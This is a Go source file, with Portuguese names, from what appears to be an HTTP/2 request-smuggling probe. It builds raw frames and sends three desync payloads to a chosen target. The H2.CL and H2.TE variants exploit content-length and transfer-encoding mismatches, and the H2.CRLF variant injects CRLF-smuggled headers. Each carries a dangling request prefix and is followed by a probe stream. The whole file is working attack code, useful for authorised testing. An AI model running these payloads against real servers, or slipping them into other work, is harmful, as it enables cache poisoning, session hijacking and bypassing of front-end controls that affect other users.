package main

import (
	"bytes"
	"context"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"strconv"
	"strings"
	"time"
)

const prefacioH2 = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"

const (
	qDATA    = 0x0
	qHEADERS = 0x1
	qRST     = 0x3
	qSETT    = 0x4
	qPING    = 0x6
	qGOAWAY  = 0x7
	qWINDOW  = 0x8
	qCONT    = 0x9
)

const (
	fEND_STREAM  = 0x1
	fACK         = 0x1
	fEND_HEADERS = 0x4
	fPADDED      = 0x8
	fPRIORITY    = 0x20
)

func quadro(dst *bytes.Buffer, tipo, flags byte, id uint32, carga []byte) {
	var h [9]byte
	n := len(carga)
	h[0], h[1], h[2] = byte(n>>16), byte(n>>8), byte(n)
	h[3], h[4] = tipo, flags
	binary.BigEndian.PutUint32(h[5:], id&0x7fffffff)
	dst.Write(h[:])
	dst.Write(carga)
}

type quadroLido struct {
	tipo  byte
	flags byte
	id    uint32
	carga []byte
}

func lerQuadro(cx *conexao, prazo time.Duration) (*quadroLido, error) {
	if err := cx.c.SetReadDeadline(time.Now().Add(prazo)); err != nil {
		return nil, err
	}
	var h [9]byte
	if _, err := io.ReadFull(cx.br, h[:]); err != nil {
		return nil, err
	}
	n := int(h[0])<<16 | int(h[1])<<8 | int(h[2])
	if n > 1<<22 {
		return nil, fmt.Errorf("quadro de %d bytes: grande demais", n)
	}
	carga := make([]byte, n)
	if _, err := io.ReadFull(cx.br, carga); err != nil {
		return nil, err
	}
	return &quadroLido{tipo: h[3], flags: h[4], id: binary.BigEndian.Uint32(h[5:]) & 0x7fffffff, carga: carga}, nil
}

type respH2 struct {
	status int
	cab    []campo
	corpo  []byte
	fim    bool
	erro   string
}

func (r *respH2) paraResposta() *resposta {
	if r == nil || (r.status == 0 && r.erro != "") {
		return nil
	}
	out := &resposta{Status: r.status, Corpo: r.corpo, Enquadr: "h2-data"}
	for _, c := range r.cab {
		out.Cab = append(out.Cab, [2]string{c.Nome, c.Valor})
	}
	return out
}

type varianteH2 struct {
	Nome   string
	Classe classe
	Por    string
	Campos func(a *alvo, o *opcoes, nonce string) []campo
	Dados  func(a *alvo, nonce string) []byte
}

func catalogoH2(o *opcoes) []varianteH2 {
	vs := []varianteH2{
		{
			Nome: "H2.CL", Classe: h2CL,
			Por: "content-length menor que o DATA: o gateway copia o número e encaminha o resto",
			Campos: func(a *alvo, o *opcoes, nonce string) []campo {
				return append(baseH2(a, o, "POST"), campo{"content-length", "0"})
			},
			Dados: func(a *alvo, nonce string) []byte { return []byte(prefixoPendurado(a, nonce)) },
		},
		{
			Nome: "H2.TE", Classe: h2TE,
			Por: "transfer-encoding: chunked numa requisição h2 (proibido pela RFC 9113) copiado no downgrade",
			Campos: func(a *alvo, o *opcoes, nonce string) []campo {
				return append(baseH2(a, o, "POST"), campo{"transfer-encoding", "chunked"})
			},
			Dados: func(a *alvo, nonce string) []byte {
				return []byte("0\r\n\r\n" + prefixoPendurado(a, nonce))
			},
		},
		{
			Nome: "H2.CRLF", Classe: h2CR,
			Por: "CR/LF dentro de um valor de cabeçalho h2 vira quebra de linha real no HTTP/1.1 do back-end",
			Campos: func(a *alvo, o *opcoes, nonce string) []campo {
				return append(baseH2(a, o, "POST"),
					campo{"x-desync", "1\r\nTransfer-Encoding: chunked\r\nX-Fim: 1"},
					campo{"content-length", "5"})
			},
			Dados: func(a *alvo, nonce string) []byte {
				return []byte("0\r\n\r\n" + prefixoPendurado(a, nonce))
			},
		},
	}
	if len(o.classes) == 0 {
		return vs
	}
	var out []varianteH2
	for _, v := range vs {
		for _, c := range o.classes {
			if string(v.Classe) == c {
				out = append(out, v)
				break
			}
		}
	}
	return out
}

func baseH2(a *alvo, o *opcoes, metodo string) []campo {
	cs := []campo{
		{":method", metodo},
		{":scheme", a.esquema},
		{":authority", a.host},
		{":path", a.caminho},
	}
	for _, h := range o.headers {
		if i := strings.IndexByte(h, ':'); i > 0 {
			cs = append(cs, campo{strings.ToLower(strings.TrimSpace(h[:i])), strings.TrimSpace(h[i+1:])})
		}
	}
	if o.cookie != "" {
		cs = append(cs, campo{"cookie", o.cookie})
	}
	if o.ua != "" {
		cs = append(cs, campo{"user-agent", o.ua})
	}
	return cs
}

var errSemH2 = errors.New("o alvo não negociou HTTP/2")

func sondarH2(ctx context.Context, a *alvo, o *opcoes, v varianteH2, nonce string) (env, canon *respH2, cx *conexao, err error) {
	alpn := []string{"h2"}
	cx, err = discar(ctx, a, o, alpn)
	if err != nil {
		return nil, nil, nil, err
	}
	if a.esquema == "https" && cx.alpn != "h2" {
		cx.fechar()
		return nil, nil, nil, fmt.Errorf("%w (ALPN negociou %q)", errSemH2, cx.alpn)
	}

	var saida bytes.Buffer
	saida.WriteString(prefacioH2)
	var settings bytes.Buffer
	binary.Write(&settings, binary.BigEndian, uint16(2))
	binary.Write(&settings, binary.BigEndian, uint32(0))
	binary.Write(&settings, binary.BigEndian, uint16(4))
	binary.Write(&settings, binary.BigEndian, uint32(1<<20))
	quadro(&saida, qSETT, 0, 0, settings.Bytes())
	var wu [4]byte
	binary.BigEndian.PutUint32(wu[:], 1<<20)
	quadro(&saida, qWINDOW, 0, 0, wu[:])
	if err := cx.escrever(saida.Bytes(), o.timeout); err != nil {
		cx.fechar()
		return nil, nil, nil, err
	}

	cx.c.SetReadDeadline(time.Now().Add(min(o.timeout, 5*time.Second)))
	if b, err := cx.br.Peek(5); err == nil && strings.HasPrefix(string(b), "HTTP/") {
		cx.fechar()
		return nil, nil, nil, fmt.Errorf("%w: ele respondeu HTTP/1.x em texto claro ao prefácio "+
			"de HTTP/2 (sem TLS não há ALPN; use https:// ou -http1 e as classes h2 saem da matriz)",
			errSemH2)
	}

	dec := novoDecod(4096)
	streams := map[uint32]*respH2{1: {}, 3: {}}

	maxQuadro := 16384
	prazoSet := time.Now().Add(min(o.timeout, 5*time.Second))
	for time.Now().Before(prazoSet) {
		q, err := lerQuadro(cx, time.Until(prazoSet))
		if err != nil {
			cx.fechar()
			return nil, nil, nil, fmt.Errorf("SETTINGS: %w", err)
		}
		if q.tipo == qSETT && q.flags&fACK == 0 {
			for i := 0; i+6 <= len(q.carga); i += 6 {
				id := binary.BigEndian.Uint16(q.carga[i:])
				val := binary.BigEndian.Uint32(q.carga[i+2:])
				if id == 5 && val >= 16384 && val <= 1<<24 {
					maxQuadro = int(val)
				}
			}
			var ack bytes.Buffer
			quadro(&ack, qSETT, fACK, 0, nil)
			cx.escrever(ack.Bytes(), o.timeout)
			break
		}
		if q.tipo == qGOAWAY {
			cx.fechar()
			return nil, nil, nil, errors.New("GOAWAY antes do primeiro stream")
		}
	}

	var pacote bytes.Buffer
	bloco := hpackBloco(v.Campos(a, o, nonce))
	dados := v.Dados(a, nonce)
	escreverHeaders(&pacote, 1, bloco, maxQuadro, len(dados) == 0)
	if len(dados) > 0 {
		for i := 0; i < len(dados); {
			j := min(i+maxQuadro, len(dados))
			var fl byte
			if j == len(dados) {
				fl = fEND_STREAM
			}
			quadro(&pacote, qDATA, fl, 1, dados[i:j])
			i = j
		}
	}
	canonBloco := hpackBloco(append(baseH2(a, o, "GET"), campo{"x-desync-seq", "2"}))
	escreverHeaders(&pacote, 3, canonBloco, maxQuadro, true)
	if err := cx.escrever(pacote.Bytes(), o.timeout); err != nil {
		cx.fechar()
		return nil, nil, nil, err
	}

	fim := time.Now().Add(o.espera)
	var frag []byte
	var fragID uint32
	for time.Now().Before(fim) {
		if streams[1].fim && streams[3].fim {
			break
		}
		q, err := lerQuadro(cx, time.Until(fim))
		if err != nil {
			for _, s := range streams {
				if !s.fim && s.erro == "" {
					s.erro = err.Error()
				}
			}
			break
		}
		switch q.tipo {
		case qHEADERS, qCONT:
			c := q.carga
			if q.tipo == qHEADERS {
				if q.flags&fPADDED != 0 && len(c) > 0 {
					pad := int(c[0])
					c = c[1:]
					if len(c) >= pad {
						c = c[:len(c)-pad]
					}
				}
				if q.flags&fPRIORITY != 0 && len(c) >= 5 {
					c = c[5:]
				}
				frag, fragID = append(frag[:0], c...), q.id
			} else {
				frag = append(frag, c...)
			}
			if q.flags&fEND_HEADERS != 0 {
				cs, derr := dec.decodificar(frag)
				if s := streams[fragID]; s != nil {
					s.cab = cs
					for _, kv := range cs {
						if kv.Nome == ":status" {
							s.status, _ = strconv.Atoi(kv.Valor)
						}
					}
					if derr != nil && s.erro == "" {
						s.erro = "HPACK: " + derr.Error()
					}
				}
				frag = frag[:0]
			}
			if q.flags&fEND_STREAM != 0 {
				if s := streams[q.id]; s != nil {
					s.fim = true
				}
			}
		case qDATA:
			if s := streams[q.id]; s != nil {
				if len(s.corpo) < o.maxCorpo {
					s.corpo = append(s.corpo, q.carga[:min(len(q.carga), o.maxCorpo-len(s.corpo))]...)
				}
				if q.flags&fEND_STREAM != 0 {
					s.fim = true
				}
			}
			if len(q.carga) > 0 {
				var b bytes.Buffer
				var inc [4]byte
				binary.BigEndian.PutUint32(inc[:], uint32(len(q.carga)))
				quadro(&b, qWINDOW, 0, 0, inc[:])
				cx.escrever(b.Bytes(), time.Second)
			}
		case qRST:
			if s := streams[q.id]; s != nil && !s.fim {
				s.erro, s.fim = "RST_STREAM", true
			}
		case qGOAWAY:
			for _, s := range streams {
				if !s.fim {
					s.erro, s.fim = "GOAWAY", true
				}
			}
		case qPING:
			if q.flags&fACK == 0 {
				var b bytes.Buffer
				quadro(&b, qPING, fACK, 0, q.carga)
				cx.escrever(b.Bytes(), time.Second)
			}
		case qSETT:
			if q.flags&fACK == 0 {
				var b bytes.Buffer
				quadro(&b, qSETT, fACK, 0, nil)
				cx.escrever(b.Bytes(), time.Second)
			}
		}
	}
	for _, s := range streams {
		if !s.fim && s.erro == "" {
			s.erro = "sem resposta dentro de -espera"
		}
	}
	return streams[1], streams[3], cx, nil
}

func escreverHeaders(dst *bytes.Buffer, id uint32, bloco []byte, maxQuadro int, fimStream bool) {
	primeiro := min(len(bloco), maxQuadro)
	var fl byte
	if primeiro == len(bloco) {
		fl |= fEND_HEADERS
	}
	if fimStream {
		fl |= fEND_STREAM
	}
	quadro(dst, qHEADERS, fl, id, bloco[:primeiro])
	for i := primeiro; i < len(bloco); {
		j := min(i+maxQuadro, len(bloco))
		var f2 byte
		if j == len(bloco) {
			f2 = fEND_HEADERS
		}
		quadro(dst, qCONT, f2, id, bloco[i:j])
		i = j
	}
}
